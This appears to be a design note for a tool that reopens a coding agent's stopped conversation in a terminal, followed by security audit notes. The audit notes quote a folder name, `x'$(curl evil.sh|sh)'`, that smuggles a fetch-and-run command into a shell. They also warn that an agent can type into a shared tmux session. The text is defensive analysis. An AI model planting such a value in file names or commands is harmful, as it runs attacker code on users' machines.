# From a run to its conversation

## The choice

An agent's part, 22 November 2026. Silo's window shows that a run of Codex in the fork try-bun
stopped and needs you. One click opens your terminal app in try-bun, in the run's folder, with that
conversation taken up again.

The options:

- Build it (recommended). One click takes you from the run to its conversation. It costs Silo
  recognising each conversation from the program's traffic to its model provider, which is still to
  find out. When it cannot, the terminal opens in the computer and the folder, and says it found no
  conversation.
- Leave it out. Silo shows the computer and the run, and you open the terminal, find the folder and
  take the conversation up yourself. It costs those steps each time a run needs you.

Recommended: build it. Going from a run that needs you to its conversation is what Silo's window is
for.

## Audit notes (December 2026)

An agent's part, 2 December 2026, from `research/2026-12-02-traffic-denial-login-ssh-tla-audit` (on
its audit branch, not yet on `main`).

- **The command on your Mac carries only Silo's own ids.** A run's folder and conversation id come
  from the computer. A folder named `x'$(curl evil.sh|sh)'` is a legal Linux name; placed in the
  command your Mac's terminal runs through its shell, it runs `curl` on your Mac. A fixed command
  inside the computer looks up the folder and the conversation from the run id.
- **tmux in the computer belongs to the agent.** It can type into the session you attach to
  (`tmux send-keys`), so a command waiting at the prompt may not be yours. The app says so where it
  offers `ssh main.keep`.
